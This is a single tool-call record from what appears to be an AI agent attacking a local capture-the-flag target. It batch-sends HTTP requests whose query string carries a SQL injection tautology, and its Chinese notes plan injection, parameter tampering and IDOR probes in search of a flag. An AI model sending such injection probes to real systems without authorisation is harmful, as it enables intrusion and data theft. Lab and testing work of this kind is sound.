# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 批量测试AJAX端点SQL注入与参数篡改，若发现差异化响应或flag则分析；否则继续IDOR测试","directly_call_identifier":"sql_injection_probe_ajax_endpoints","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32788","concurrent":4,"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","max-body-size":4096,"method":"GET","paths":"/total_loan_payments\n/loan_details\n/profile\n/home","query-params":"principal=1' OR '1'='1\u0026payment=100\u0026term=60","redirect-times":0,"timeout":10},"next_movements":[{"content":"对/total_loan_payments等AJAX端点进行SQL注入探测","id":"sql_injection_ajax_test","op":"add"},{"id":"sql_injection_ajax_test","op":"doing"}]}
```

